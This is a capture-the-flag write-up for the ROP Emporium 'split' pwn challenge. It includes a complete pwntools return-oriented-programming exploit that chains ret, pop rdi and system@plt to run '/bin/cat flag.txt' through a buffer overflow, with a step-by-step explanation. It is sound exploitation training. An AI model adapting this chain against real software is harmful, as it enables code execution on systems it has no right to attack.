---
title: "split"
date: 2026-12-18
platform: "ropemporium.com"
category: "pwn"
difficulty: "Medium"
points: 50
arch: "x86-64"
format: "ELF"
time: "1 hr"
minutes: 60
tags: ["rop", "system", "pop rdi"]
class: ["ROP"]
---
`file split`
![screenshot](/img/crackmes/split/7d82e836a67dafc0b7f3ea78d9749f6c.png)

`checksec split`
![screenshot](/img/crackmes/split/95c291ece4bd0a7eb5f2b46c61a05114.png)


here is what we are shown when we launch the program:
![screenshot](/img/crackmes/split/fc13064624e41a485113e8e7a90ec591.png)

here is the `pwnme` function in ghidra:
![screenshot](/img/crackmes/split/dba337690ee89af71b5c5b8aa5f23ce7.png)

we can see that there is a buffer overflow vulnerability, here is the offset I found via feeding it `cyclic 200`:
![screenshot](/img/crackmes/split/18747652e480bac13853e2396df917ce.png)

(the challenge intro told us that there indeed IS a system /bin/sh within the binary, so I don't need to stress over finding that)

here is the script that I managed to write:
```
#the essentials
from pwn import *
context.binary = elf = ELF('/home/sin/Downloads/split/split')
p = process(elf.path)


#the rop basics
rop = ROP(elf)
ret = rop.find_gadget(['ret'])[0] #always need a ret
pop_rdi = rop.find_gadget(['pop rdi', 'ret'])[0]
binsh = next(elf.search(b'/bin/cat flag.txt'))
system = elf.plt['system']

#the payload
offset = b'A' * 40

payload = offset + p64(ret) + p64(pop_rdi) + p64(binsh) + p64(system)
p.send(payload)
p.interactive()
```

and here it is in action:
![screenshot](/img/crackmes/split/3522da29059163b04128f80d477c0918.png)


since this is one of the first opening challenges that actually exposes someone to ROP, I will now take the time to fully explain my script and why it does what it does and how (also I myself want to know even more so extra research wont hurt):

first of all, we are doing ROP in this program because NX is ON, meaning the stack is marked as non-executable, we can NOT inject shellcode and jump to it, so -> instead of bringing our own code to pwn this, we are going to reuse the code that is already in the binary, which is allowed to execute, that reuse itself IS the ROP

So, first we have the ret, which returns to the next address on the stack. In this chain its job is stack alignment, it shifts RSP by 8 so system doesn't crash on movaps. We find it with a ROP gadget.

Then, pop_rdi, which pops the next value off the stack into RDI (overwriting whatever RDI held). We've placed binsh in that slot, so RDI ends up holding the address of /bin/cat flag.txt.

After that, system, which actually executes — it reads its argument from RDI, which is now pointing at /bin/cat flag.txt. That's how the ROP payload is structured.
